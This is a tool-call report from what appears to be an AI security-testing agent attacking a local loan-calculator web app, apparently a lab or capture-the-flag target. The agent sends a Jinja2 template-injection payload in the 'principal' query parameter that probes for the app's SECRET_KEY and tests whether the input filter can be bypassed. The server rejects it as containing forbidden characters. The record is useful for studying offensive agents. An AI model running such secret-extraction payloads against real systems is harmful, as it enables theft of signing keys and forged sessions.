# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: probe_config_get_length
- **Call ID**: 3JD2oSfcOqzLVDZGXnhQdWFONHI

## Parameters

Parameter generation took **22.90s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_config_get_length",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(config.get('SECRET_KEY')|length)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10,
    "https": "auto"
  },
  "call_expectations": "~3s, success if 200 with numeric loan_principal (proves config.get syntax passes filter and |length filter makes output numeric); forbidden characters if get or ' or . is filtered; not a number if it passes filter but renders non-numeric"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(config.get('SECRET_KEY')|length)%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (358 bytes):
GET /total_loan_payments?principal=%7B%25print%28config.get%28%27SECRET_KEY%27%29%7Clength%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 119ns, connect: 175.833µs, server: 3.302041ms, total: 3.966126ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] request packet [size:358] saved to /home/djx/yakit-projects/temp/http-request-1005664910.txt
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-358574780.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:52:01 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
